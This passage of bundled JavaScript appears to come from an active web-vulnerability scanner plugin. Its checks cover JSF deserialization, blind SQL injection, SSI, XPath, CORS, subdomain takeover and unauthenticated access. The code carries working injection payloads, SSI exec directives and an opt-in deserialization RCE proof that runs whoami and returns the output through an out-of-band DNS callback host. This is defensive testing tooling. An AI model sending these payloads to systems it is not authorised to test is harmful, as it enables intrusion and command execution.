  return Date.parse(/(?:Z|[+-]\d\d:?\d\d)$/i.test(iso) ? iso : `${iso}Z`);
}
function jsfHasCallback(events, host, since) {
  return events.some((event) => event.hostname.toLowerCase().replace(/\.$/, "") === host && jsfEventTime(event.created_at) >= since - 5000);
}
function jsfRceOutput(events, markerHost, zone, since) {
  const marker = events.find((event) => event.hostname.toLowerCase().replace(/\.$/, "") === markerHost && jsfEventTime(event.created_at) >= since - 5000);
  if (!marker) return;
  const markerAt = jsfEventTime(marker.created_at);
  for (const event of events) {
    const host = event.hostname.toLowerCase().replace(/\.$/, "");
    const at = jsfEventTime(event.created_at);
    if (at < markerAt - 2000 || at > markerAt + 3e4 || !host.endsWith(`.${markerHost}`)) continue;
    const output = host.slice(0, -(markerHost.length + 1));
    if (/^[a-z0-9](?:[a-z0-9-]{0,38}[a-z0-9])?$/.test(output)) return output;
  }
}
async function jsfPollCallback(fetcher, settings, host, since, output = false, waitMs = 9e4) {
  const deadline = Date.now() + waitMs;
  while (Date.now() < deadline) {
    const headers = { Accept: "application/json" };
    if (settings.apiKey) headers["Api-Key"] = settings.apiKey;
    const response = await fetcher(settings.apiURL, { headers });
    if (response.status !== 200) throw new Error(`Callback API returned HTTP ${response.status}`);
    const events = jsfOobEvents(await response.json());
    const match = output ? jsfRceOutput(events, host, settings.zone, since) : jsfHasCallback(events, host, since);
    if (match) return match;
    if (Date.now() < deadline) await new Promise((resolve) => setTimeout(resolve, Math.min(6500, Math.max(0, deadline - Date.now()))));
  }
  return output ? void 0 : false;
}
function jsfProbeSpec(source, payload) {
  if (source.getMethod?.() !== "POST") return;
  const body = source.getBody?.()?.toText?.() ?? "";
  if (!/(^|&)jsf_tree_64=/i.test(body)) return;
  const spec = source.toSpec();
  spec.setBody(body.replace(/(^|&)jsf_tree_64=[^&]*/i, (_whole, prefix) => `${prefix}jsf_tree_64=${encodeURIComponent(payload)}`));
  spec.removeHeader?.("Content-Length");
  return spec;
}
function jsfCallbackHost(prefix, zone) {
  return `${prefix}-${createPrefixedRandomId("").replace(/[^a-z0-9]/gi, "").toLowerCase().slice(0, 20)}.${zone}`;
}
var jsf_deser_dns_proof_default = defineCheck(({ step }) => {
  step("prove-dns", async (state, context) => {
    const settings = await jsfOobSettings(context.sdk);
    const host = jsfCallbackHost("jsf", settings.zone);
    const spec = jsfProbeSpec(context.target.request, jsfUrlDnsPayload(host));
    if (!spec) return done({ state });
    const since = Date.now();
    const sent = await context.sdk.requests.send(spec);
    const { fetch: httpFetch } = await import("caido:http");
    if (!await jsfPollCallback(httpFetch, settings, host, since)) return done({ state });
    return done({ state, findings: [{
      name: "JSF Java deserialization DNS callback",
      description: `A unique URLDNS Java object in jsf_tree_64 caused a DNS lookup to ${host}. This proves server-side processing of the serialized object for this request. It does not prove command execution.`,
      severity: Severity.MEDIUM,
      validationStatus: "confirmed",
      correlation: { requestID: sent.request.getId(), locations: [] }
    }] });
  });
  return {
    metadata: { id: "jsf-deser-dns-proof", name: "JSF deserialization DNS proof", description: "Optional POST proof using a unique OOB DNS callback; requires Setup", type: "active", tags: [Tags.DESERIALIZATION, Tags.FRAMEWORK], severities: [Severity.MEDIUM], aggressivity: { minRequests: 0, maxRequests: 1 } },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: () => true
  };
});
var jsf_deser_rce_proof_default = defineCheck(({ step }) => {
  step("prove-command", async (state, context) => {
    if (!context.config.allowJsfRceProof) return done({ state });
    const source = context.target.request;
    const previous = FindingsStore.get().getAll().some((finding) => finding.checkID === "jsf-deser-dns-proof" && finding.validationStatus === "confirmed" && Number(finding.historyRequestID) === Number(source.getId()) && String(finding.host ?? "").toLowerCase().replace(/\.$/, "") === String(source.getHost() ?? "").toLowerCase().replace(/\.$/, "") && finding.path === source.getPath());
    if (!previous) return done({ state });
    const settings = await jsfOobSettings(context.sdk);
    const host = jsfCallbackHost("rce", settings.zone);
    const spec = jsfProbeSpec(source, jsfRcePayload(host));
    if (!spec) return done({ state });
    const since = Date.now();
    const sent = await context.sdk.requests.send(spec);
    const { fetch: httpFetch } = await import("caido:http");
    const output = await jsfPollCallback(httpFetch, settings, host, since, true);
    if (!output) return done({ state });
    return done({ state, findings: [{
      name: "JSF Java deserialization command execution",
      description: `After a prior DNS proof on this same saved request, a CC6 gadget attempted the fixed whoami command. The OOB service observed a nonce-bound marker and output label ${output}. The output label is limited to DNS-safe characters.`,
      severity: Severity.CRITICAL,
      validationStatus: "confirmed",
      correlation: { requestID: sent.request.getId(), locations: [] }
    }] });
  });
  return {
    metadata: { id: "jsf-deser-rce-proof", name: "JSF deserialization RCE proof (CC6)", description: "Explicit opt-in after a confirmed DNS proof on the same saved request; attempts fixed whoami and checks nonce-bound OOB output", type: "active", tags: [Tags.DESERIALIZATION, Tags.RCE], severities: [Severity.CRITICAL], aggressivity: { minRequests: 0, maxRequests: 1 } },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: () => true
  };
});

// packages/backend/src/checks/sqli-boolean-blind/index.ts
function buildPairs(baseValue) {
  return [
    {
      truePayload: baseValue + "' AND '1'='1",
      falsePayload: baseValue + "' AND '1'='2",
      flavor: "single-quote string context"
    },
    {
      truePayload: baseValue + " AND 1=1",
      falsePayload: baseValue + " AND 1=2",
      flavor: "numeric context"
    }
  ];
}
function bodyLength(text) {
  return text === void 0 ? -1 : text.length;
}
function pctDiff(a, b) {
  const base = Math.max(a, 1);
  return Math.abs(a - b) / base;
}
var sqli_boolean_blind_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        testParams,
        currentParamIndex: 0
      }
    });
  });
  step("testParam", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    const advance = () => continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        currentParamIndex: state.currentParamIndex + 1
      }
    });
    const baselineSpec = currentParam.inject(currentParam.value);
    const baselineResult = await context.sdk.requests.send(baselineSpec);
    const baselineRepeat = await context.sdk.requests.send(currentParam.inject(currentParam.value));
    const baselineLen = bodyLength(baselineResult.response?.getBody()?.toText());
    const repeatLen = bodyLength(baselineRepeat.response?.getBody()?.toText());
    if (baselineLen <= 0 || repeatLen <= 0 || pctDiff(baselineLen, repeatLen) > 0.02 || baselineResult.response?.getCode() !== baselineRepeat.response?.getCode()) {
      return advance();
    }
    for (const pair of buildPairs(currentParam.value)) {
      const trueResult = await context.sdk.requests.send(
        currentParam.inject(pair.truePayload)
      );
      const falseResult = await context.sdk.requests.send(
        currentParam.inject(pair.falsePayload)
      );
      const trueRepeat = await context.sdk.requests.send(currentParam.inject(pair.truePayload));
      const falseRepeat = await context.sdk.requests.send(currentParam.inject(pair.falsePayload));
      const trueLen = bodyLength(trueResult.response?.getBody()?.toText());
      const falseLen = bodyLength(falseResult.response?.getBody()?.toText());
      const trueRepeatLen = bodyLength(trueRepeat.response?.getBody()?.toText());
      const falseRepeatLen = bodyLength(falseRepeat.response?.getBody()?.toText());
      if (trueLen <= 0 || falseLen <= 0 || trueRepeatLen <= 0 || falseRepeatLen <= 0) {
        continue;
      }
      const trueMatchesBaseline = pctDiff(baselineLen, trueLen) <= 0.05;
      const falseDiffersBaseline = pctDiff(baselineLen, falseLen) > 0.1;
      const falseDiffersTrue = pctDiff(trueLen, falseLen) > 0.1;
      const repeatStable = pctDiff(trueLen, trueRepeatLen) <= 0.02 && pctDiff(falseLen, falseRepeatLen) <= 0.02;
      const statusStable = trueResult.response?.getCode() === baselineResult.response?.getCode() && trueRepeat.response?.getCode() === baselineResult.response?.getCode() && falseResult.response?.getCode() === falseRepeat.response?.getCode();
      if (trueMatchesBaseline && falseDiffersBaseline && falseDiffersTrue && pctDiff(baselineLen, trueRepeatLen) <= 0.05 && pctDiff(baselineLen, falseRepeatLen) > 0.1 && repeatStable && statusStable) {
        return done({
          findings: [
            {
              name: "Reproducible boolean differential in '" + currentParam.name + "'",
              description: `Parameter \`${currentParam.name}\` in ${currentParam.source} showed a repeatable boolean differential (${pair.flavor}). This is a strong SQL injection signal; query control and impact still require manual validation. Original parameter value is omitted from this report.

**TRUE suffix:** \`${pair.truePayload.slice(currentParam.value.length)}\`
**FALSE suffix:** \`${pair.falsePayload.slice(currentParam.value.length)}\`

**Response lengths:** baseline ${baselineLen}/${repeatLen}; TRUE ${trueLen}/${trueRepeatLen}; FALSE ${falseLen}/${falseRepeatLen} bytes.`,
              severity: Severity.HIGH,
              correlation: {
                requestID: trueResult.request.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return advance();
  });
  return {
    runOnDiscoveredTarget: true,
    metadata: {
      id: "boolean-blind-sqli",
      name: "Boolean-Based Blind SQL Injection",
      description: "Detects boolean-based blind SQL injection using a TRUE/FALSE differential against a baseline to confirm the finding with high confidence",
      type: "active",
      tags: [Tags.SQLI, Tags.INJECTION],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 6,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().withQueryKeys().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0
    }),
    when: (target) => hasParameters(target)
  };
});

// packages/backend/src/checks/ssi-injection/index.ts
var EXEC_MARKER = "SSIMARKER7731";
var PAYLOADS2 = [
  {
    payload: `<!--#exec cmd="echo ${EXEC_MARKER}" -->`,
    kind: "exec",
    severity: Severity.CRITICAL
  },
  {
    payload: `<!--#echo var="DATE_LOCAL" -->`,
    kind: "echo",
    severity: Severity.HIGH
  },
  {
    payload: `<!--#printenv -->`,
    kind: "printenv",
    severity: Severity.HIGH
  }
];
var DATE_SIGNATURE = /\b(Mon|Tue|Wed|Thu|Fri|Sat|Sun)[a-z]*,?\s/;
var PRINTENV_SIGNATURE = /(DOCUMENT_ROOT|SERVER_SOFTWARE|HTTP_HOST|SERVER_NAME)=/;
var ssi_injection_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        testParams,
        currentParamIndex: 0
      }
    });
  });
  step("testParam", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    const advance = () => continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        currentParamIndex: state.currentParamIndex + 1
      }
    });
    for (const p of PAYLOADS2) {
      const testValue = currentParam.value + p.payload;
      const { request, response } = await context.sdk.requests.send(
        currentParam.inject(testValue)
      );
      const body = response?.getBody()?.toText();
      if (body === void 0) continue;
      const rawPayloadPresent = body.includes(p.payload);
      if (rawPayloadPresent) continue;
      let confirmed = false;
      let evidence = "";
      if (p.kind === "exec") {
        if (body.includes(EXEC_MARKER)) {
          confirmed = true;
          evidence = `Command output marker \`${EXEC_MARKER}\` was echoed by the server.`;
        }
      } else if (p.kind === "echo") {
        if (DATE_SIGNATURE.test(body)) {
          confirmed = true;
          evidence = "The DATE_LOCAL variable was expanded to a server date string.";
        }
      } else if (p.kind === "printenv") {
        if (PRINTENV_SIGNATURE.test(body)) {
          confirmed = true;
          evidence = "Server environment variables were expanded in the response.";
        }
      }
      if (confirmed) {
        return done({
          findings: [
            {
              name: (p.kind === "exec" ? "Server-Side Includes RCE in parameter '" : "Server-Side Includes Injection in parameter '") + currentParam.name + "'",
              description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to Server-Side Includes (SSI) injection. The injected directive was evaluated by the server.

${evidence}

**Payload used:**
\`\`\`
${p.payload}
\`\`\`${p.kind === "exec" ? "\n\n\u26A0\uFE0F The `exec` directive indicates command execution (Remote Code Execution)." : ""}`,
              severity: p.severity,
              correlation: {
                requestID: request.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return advance();
  });
  return {
    metadata: {
      id: "ssi-injection",
      name: "Server-Side Includes Injection",
      description: "Detects SSI injection by confirming server-side evaluation of injected directives (exec/echo/printenv) while the raw directive is absent",
      type: "active",
      tags: [Tags.SSI, Tags.INJECTION, Tags.RCE],
      severities: [Severity.CRITICAL, Severity.HIGH],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0
    }),
    when: (target) => hasParameters(target)
  };
});

// packages/backend/src/checks/subdomain-takeover-dns/index.ts
var FINGERPRINTS = [
  { provider: "GitHub Pages", any: ["There isn't a GitHub Pages site here"] },
  { provider: "AWS S3", all: ["NoSuchBucket", "s3"] },
  { provider: "AWS S3", any: ["The specified bucket does not exist"] },
  {
    provider: "Heroku",
    any: ["No Such App", "herokucdn.com/error-pages/no-such-app.html"]
  },
  { provider: "Fastly", any: ["Fastly error: unknown domain"] },
  {
    provider: "CloudFront",
    all: ["The request could not be satisfied", "CloudFront"]
  },
  { provider: "Shopify", any: ["Sorry, this shop is currently unavailable"] },
  { provider: "Bitbucket / GitHub", any: ["Repository not found"] },
  { provider: "Surge.sh", all: ["project not found", "surge.sh"] },
  { provider: "WordPress", all: ["Do you want to register", "wordpress.com"] },
  {
    provider: "YouTrack",
    any: ["is not a registered InCloud YouTrack"]
  },
  {
    provider: "UserVoice",
    any: ["This UserVoice subdomain is currently available"]
  },
  { provider: "Vercel", all: ["Unrecognized domain", "now.sh"] },
  { provider: "Vercel", all: ["Unrecognized domain", "Vercel"] },
  { provider: "Tumblr / Feedpress", any: ["The feed has not been found."] }
];
var subdomain_takeover_dns_default = defineCheck(({ step }) => {
  step("matchFingerprints", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const body = response.getBody()?.toText();
    if (body === void 0 || body.length === 0) {
      return done({ state });
    }
    const status = response.getCode();
    const likelyTakeoverContext = status >= 400 || body.length < 2e3;
    const findings = [];
    const seenProviders = /* @__PURE__ */ new Set();
    for (const fp of FINGERPRINTS) {
      if (seenProviders.has(fp.provider)) {
        continue;
      }
      const allMatch = fp.all !== void 0 && fp.all.every((s) => body.includes(s));
      const anyMatch = fp.any !== void 0 && fp.any.some((s) => body.includes(s));
      if (allMatch || anyMatch) {
        if (!likelyTakeoverContext) {
          continue;
        }
        seenProviders.add(fp.provider);
        findings.push({
          name: `Potential Subdomain Takeover (${fp.provider})`,
          description: `The response contains a fingerprint associated with an unclaimed **${fp.provider}** resource. If this host points (via CNAME/DNS) to a de-provisioned ${fp.provider} resource, an attacker may be able to claim it and serve content from this domain.

**Provider:** ${fp.provider}
**Response status:** ${status}

Verify the DNS record and confirm whether the referenced resource is unclaimed.`,
          severity: Severity.HIGH,
          correlation: {
            requestID: request.getId(),
            locations: []
          }
        });
      }
    }
    if (findings.length === 0) {
      return done({ state });
    }
    return done({ findings, state });
  });
  return {
    metadata: {
      id: "subdomain-takeover-dns",
      name: "Subdomain Takeover Fingerprint",
      description: "Detects response fingerprints of unclaimed third-party services that may allow subdomain takeover",
      type: "passive",
      tags: [Tags.SUBDOMAIN_TAKEOVER, Tags.INFRASTRUCTURE],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/unauth-api-access/index.ts
function hasAuth(request) {
  const auth = request.getHeader("authorization");
  const cookie = request.getHeader("cookie");
  return auth !== void 0 && auth.length > 0 || cookie !== void 0 && cookie.length > 0;
}
var unauth_api_access_default = defineCheck(({ step }) => {
  step("prepare", (state, context) => {
    const { request, response } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const baselineStatus = response.getCode();
    if (baselineStatus < 200 || baselineStatus >= 300) {
      return done({ state });
    }
    const baselineLength = response.getBody()?.toText()?.length ?? 0;
    return continueWith({
      nextStep: "stripAuth",
      state: { baselineStatus, baselineLength }
    });
  });
  step("stripAuth", async (state, context) => {
    try {
      const spec = context.target.request.toSpec();
      spec.removeHeader("Authorization");
      spec.removeHeader("Cookie");
      const { request: testRequest, response: testResponse } = await context.sdk.requests.send(spec);
      if (testResponse !== void 0) {
        const status = testResponse.getCode();
        const length = testResponse.getBody()?.toText()?.length ?? 0;
        const sameStatus = status >= 200 && status < 300;
        const similarLength = state.baselineLength === 0 ? length === 0 : Math.abs(length - state.baselineLength) / state.baselineLength <= 0.1;
        if (sameStatus && similarLength) {
          return done({
            findings: [
              {
                name: "Endpoint Accessible Without Authentication",
                description: `The request carried authentication (\`Authorization\` and/or \`Cookie\`). After removing those credentials the endpoint still returned status \`${status}\` with a nearly identical body (baseline ${state.baselineLength} bytes vs ${length} bytes).

This indicates authentication is not enforced server-side \u2014 a broken authentication / access-control weakness.`,
                severity: Severity.HIGH,
                correlation: {
                  requestID: testRequest.getId(),
                  locations: []
                }
              }
            ],
            state
          });
        }
      }
    } catch {
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "unauth-api-access",
      name: "Broken Authentication Enforcement",
      description: "Resends authenticated requests without credentials to detect endpoints that do not enforce authentication",
      type: "active",
      tags: [Tags.AUTH, Tags.ACCESS_CONTROL, Tags.API],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 1,
        maxRequests: 2
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    when: (target) => hasAuth(target.request),
    initState: () => ({ baselineStatus: 0, baselineLength: 0 })
  };
});

// packages/backend/src/checks/verbose-error-disclosure/index.ts
var STACK_SIGNATURES = [
  "Traceback (most recent call last)",
  "at java.",
  "System.NullReferenceException",
  "at System.",
  "Microsoft .NET Framework",
  "Fatal error:",
  "Stack trace:",
  "org.springframework",
  "com.mysql.jdbc",
  "ActiveRecord::",
  "at Object.<anonymous>",
  "/usr/local/lib/",
  "undefined method",
  "NoMethodError",
  '.py", line',
  "Exception in thread",
  "goroutine ",
  "panic:",
  "Warning: include(",
  "on line "
];
var verbose_error_disclosure_default = defineCheck(({ step }) => {
  step("checkErrors", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const body = response.getBody()?.toText();
    if (body === void 0 || body.length === 0) {
      return done({ state });
    }
    for (const signature of STACK_SIGNATURES) {
      if (body.includes(signature)) {
        return done({
          findings: [
            {
              name: "Verbose Error / Stack Trace Disclosure",
              description: `The response body contains a server-side stack trace or verbose error message, which can reveal framework versions, file paths, and internal logic useful for further attacks.

**Signature detected:**
\`\`\`
${signature}
\`\`\`

**Remediation:** Disable debug/verbose error output in production and return generic error pages.`,
              severity: Severity.MEDIUM,
              correlation: { requestID: request.getId(), locations: [] }
            }
          ],
          state
        });
      }
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "verbose-error-disclosure",
      name: "Verbose Error / Stack Trace Disclosure",
      description: "Detects server-side stack traces and verbose error messages in responses that leak framework, path, and version information",
      type: "passive",
      tags: [Tags.INFORMATION_DISCLOSURE, Tags.ERROR_HANDLING, Tags.DEBUG],
      severities: [Severity.MEDIUM],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: (target) => target.response !== void 0
  };
});

// packages/backend/src/checks/xpath-injection/index.ts
var ERROR_PAYLOADS = ["'", '"', "*/*", "count(//*)", "' or 1=1 or ''='"];
var ERROR_SIGNATURES2 = [
  "XPathException",
  "MS.Internal.Xml",
  "Unknown error in XPath",
  "org.apache.xpath",
  "xmlXPathEval",
  "SimpleXMLElement::xpath",
  "xpath_eval",
  "Expression must evaluate to a node-set",
  "A closing bracket expected",
  "javax.xml.xpath"
];
function bodyLength2(text) {
  return text === void 0 ? -1 : text.length;
}
var xpath_injection_default = defineCheck(({ step }) => {
  step("findParameters", (state, context) => {
    const testParams = extractParameters2(context);
    if (testParams.length === 0) {
      return done({ state });
    }
    return continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        testParams,
        currentParamIndex: 0
      }
    });
  });
  step("testParam", async (state, context) => {
    if (state.testParams.length === 0 || state.currentParamIndex >= state.testParams.length) {
      return done({ state });
    }
    const currentParam = state.testParams[state.currentParamIndex];
    if (currentParam === void 0) {
      return done({ state });
    }
    const advance = () => continueWith({
      nextStep: "testParam",
      state: {
        ...state,
        currentParamIndex: state.currentParamIndex + 1
      }
    });
    const originalBody = context.target.response?.getBody()?.toText() ?? void 0;
    for (const payload of ERROR_PAYLOADS) {
      const testValue = currentParam.value + payload;
      const { request, response } = await context.sdk.requests.send(
        currentParam.inject(testValue)
      );
      const body = response?.getBody()?.toText();
      if (body === void 0) continue;
      for (const signature of ERROR_SIGNATURES2) {
        if (body.includes(signature) && !(originalBody ?? "").includes(signature)) {
          return done({
            findings: [
              {
                name: "XPath Injection in parameter '" + currentParam.name + "'",
                description: `Parameter \`${currentParam.name}\` in ${currentParam.source} is vulnerable to XPath injection. An XPath/XML parser error was triggered by the injected payload, indicating user input reaches an XPath query.

**Payload used:**
\`\`\`
${testValue}
\`\`\`

**Error signature detected:**
\`\`\`
${signature}
\`\`\``,
                severity: Severity.HIGH,
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state
          });
        }
      }
    }
    const trueRes = await context.sdk.requests.send(
      currentParam.inject(currentParam.value + "' or '1'='1")
    );
    const falseRes = await context.sdk.requests.send(
      currentParam.inject(currentParam.value + "' and '1'='2")
    );
    const trueLen = bodyLength2(trueRes.response?.getBody()?.toText());
    const falseLen = bodyLength2(falseRes.response?.getBody()?.toText());
    if (trueLen >= 0 && falseLen >= 0) {
      const base = Math.max(trueLen, 1);
      const divergence = Math.abs(trueLen - falseLen) / base;
      if (trueLen > falseLen && divergence > 0.1) {
        return done({
          findings: [
            {
              name: "Potential XPath Injection (boolean differential) in '" + currentParam.name + "'",
              description: `Parameter \`${currentParam.name}\` in ${currentParam.source} shows a boolean differential consistent with XPath injection. A TRUE condition (\`' or '1'='1\`) returned more data than a FALSE condition (\`' and '1'='2\`), suggesting the input influences an XPath node-set.

**Evidence (response body lengths):**
- TRUE: ${trueLen} bytes
- FALSE: ${falseLen} bytes`,
              severity: Severity.MEDIUM,
              correlation: {
                requestID: trueRes.request.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return advance();
  });
  return {
    metadata: {
      id: "xpath-injection",
      name: "XPath Injection",
      description: "Detects XPath injection via parser error signatures and a TRUE/FALSE boolean differential",
      type: "active",
      tags: [Tags.XPATH, Tags.INJECTION],
      severities: [Severity.HIGH, Severity.MEDIUM],
      aggressivity: {
        minRequests: 1,
        maxRequests: "Infinity"
      }
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({
      testParams: [],
      currentParamIndex: 0
    }),
    when: (target) => hasParameters(target)
  };
});

// packages/backend/src/checks/cookie-samesite/index.ts
function parseCookieName(setCookie) {
  const eqIndex = setCookie.indexOf("=");
  if (eqIndex === -1) return setCookie.trim();
  return setCookie.substring(0, eqIndex).trim();
}
function hasSameSite(setCookie) {
  return /;\s*samesite\s*=/i.test(setCookie);
}
function getSameSiteValue(setCookie) {
  const match = setCookie.match(/;\s*samesite\s*=\s*(\w+)/i);
  return match?.[1]?.toLowerCase();
}
function hasSecureFlag(setCookie) {
  return /;\s*secure\b/i.test(setCookie);
}
var cookie_samesite_default = defineCheck(({ step }) => {
  step("checkCookies", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const setCookieHeaders = response.getHeader("set-cookie");
    if (setCookieHeaders === void 0 || setCookieHeaders.length === 0) {
      return done({ state });
    }
    const affectedCookies = [];
    for (const header of setCookieHeaders) {
      const cookieName3 = parseCookieName(header);
      if (cookieName3 === "") continue;
      if (!hasSameSite(header)) {
        affectedCookies.push({ name: cookieName3, issue: "missing-samesite", requestID: request.getId(), path: request.getPath() });
      } else {
        const sameSiteValue = getSameSiteValue(header);
        if (sameSiteValue === "none" && !hasSecureFlag(header)) {
          affectedCookies.push({ name: cookieName3, issue: "none-without-secure", requestID: request.getId(), path: request.getPath() });
        }
      }
    }
    if (affectedCookies.length === 0) {
      return done({ state });
    }
    return done({ findings: [{
      name: "Cookie SameSite configuration",
      description: "One or more cookies on this host have no explicit SameSite attribute or use SameSite=None without Secure. Modern browsers normally default an omitted SameSite to Lax and reject None without Secure. This is a configuration signal; a CSRF vulnerability requires a separate, reproduced cross-site action. Cookie values are intentionally omitted.",
      severity: Severity.LOW,
      validationStatus: "suspected",
      groupKey: "same-site-policy",
      affectedCookies,
      correlation: { requestID: request.getId(), locations: [] }
    }], state });
  });
  return {
    metadata: {
      id: "cookie-samesite",
      name: "Cookie SameSite Attribute",
      description: "Groups cookies missing SameSite or using SameSite=None without Secure into one host-level configuration signal",
      type: "passive",
      tags: [Tags.COOKIES, Tags.CSRF],
      severities: [Severity.LOW],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().build(),
    initState: () => ({})
  };
});

// packages/backend/src/checks/cors-advanced/index.ts
var ATTACKER = "evil-scanner.invalid";
function createOriginTests(host, scheme) {
  const tests = [
    {
      name: "arbitrary-origin",
      origin: `${scheme}://${ATTACKER}`,
      description: "Arbitrary origin reflection \u2014 server echoes any origin"
    },
    {
      name: "subdomain-wildcard",
      origin: `${scheme}://${host}.${ATTACKER}`,
      description: "Subdomain of target used as prefix on attacker domain"
    },
    {
      name: "domain-prefix",
      origin: `${scheme}://${ATTACKER}${host}`,
      description: "Attacker domain with target as suffix"
    },
    {
      name: "null-origin",
      origin: "null",
      description: "null origin accepted (sandboxed iframe, data: URL, file:)"
    },
    {
      name: "underscore-bypass",
      origin: `${scheme}://${host}_.${ATTACKER}`,
      description: "Underscore bypass in origin validation"
    },
    {
      name: "backtick-bypass",
      origin: `${scheme}://${ATTACKER}\`${host}`,
      description: "Backtick character bypass in origin parser"
    },
    {
      name: "backslash-bypass",
      origin: `${scheme}://${host}\\@${ATTACKER}`,
      description: "Backslash bypass \u2014 some parsers treat \\ as path separator"
    },
    {
      name: "postfix-match",
      origin: `${scheme}://${host}.${ATTACKER}.com`,
      description: "Target host as subdomain of attacker-controlled domain"
    }
  ];
  if (host.split(".").length > 2) {
    tests.push({
      name: "regex-dot-bypass",
      origin: `${scheme}://${host.replace(".", "x")}`,
      description: "Unescaped dot in regex origin validation"
    });
  }
  return tests;
}
function assessSeverity(allowCredentials) {
  return allowCredentials ? Severity.MEDIUM : Severity.INFO;
}
var cors_advanced_default = defineCheck(({ step }) => {
  step("passiveCheck", (state, context) => {
    const { request, response } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const allowOriginHeader = response.getHeader("access-control-allow-origin")?.[0];
    const allowCredentialsHeader = response.getHeader("access-control-allow-credentials")?.[0];
    if (allowOriginHeader === "*" && allowCredentialsHeader?.toLowerCase() === "true") {
      return done({
        findings: [
          {
            name: "CORS Wildcard with Credentials",
            description: `The server responds with \`Access-Control-Allow-Origin: *\` AND \`Access-Control-Allow-Credentials: true\`. Browsers reject this combination for credentialed cross-origin reads. This is a configuration observation, not proof of data exposure.

**Access-Control-Allow-Origin:** \`${allowOriginHeader}\`
**Access-Control-Allow-Credentials:** \`${allowCredentialsHeader}\``,
            severity: Severity.INFO,
            validationStatus: "informational",
            correlation: {
              requestID: request.getId(),
              locations: []
            }
          }
        ],
        state
      });
    }
    const url = new URL(request.getUrl());
    const originTests = createOriginTests(url.hostname, url.protocol.slice(0, -1));
    let maxTests;
    if (context.config.aggressivity === ScanAggressivity.LOW) maxTests = 3;
    else if (context.config.aggressivity === ScanAggressivity.MEDIUM) maxTests = 6;
    else maxTests = originTests.length;
    return continueWith({
      nextStep: "testOrigin",
      state: { originTests: originTests.slice(0, maxTests), requestHost: url.hostname, requestScheme: url.protocol.slice(0, -1) }
    });
  });
  step("testOrigin", async (state, context) => {
    if (state.originTests.length === 0) {
      return done({ state });
    }
    const [currentTest, ...remainingTests] = state.originTests;
    if (currentTest === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setHeader("Origin", currentTest.origin);
      const { request, response } = await context.sdk.requests.send(spec);
      const allowOriginHeader = response?.getHeader("access-control-allow-origin")?.[0];
      const allowCredentialsHeader = response?.getHeader("access-control-allow-credentials")?.[0];
      if (allowOriginHeader !== void 0) {
        let isVulnerable = false;
        if (currentTest.name === "null-origin") {
          isVulnerable = allowOriginHeader === "null";
        } else {
          isVulnerable = allowOriginHeader === currentTest.origin;
        }
        if (isVulnerable) {
          const hasCredentials = allowCredentialsHeader?.toLowerCase() === "true";
          const severity = assessSeverity(hasCredentials);
          return done({
            findings: [
              {
                name: `CORS Misconfiguration: ${currentTest.name.replace(/-/g, " ")}`,
                description: `The server accepted a crafted Origin and reflected it in the CORS headers.

**Technique:** ${currentTest.description}

**Tested Origin:** \`${currentTest.origin}\`
**Server Response:** \`Access-Control-Allow-Origin: ${allowOriginHeader}\`
**Credentials Allowed:** ${hasCredentials ? "Header present; browser/session impact not yet verified" : "No"}

${hasCredentials ? "A browser proof with an authenticated session and sensitive response is still required before confirming a vulnerability." : "Origin reflection without credentials is generally an informational policy observation."}`,
                severity,
                validationStatus: hasCredentials ? "suspected" : "informational",
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state: { ...state, originTests: remainingTests }
          });
        }
      }
    } catch {
    }
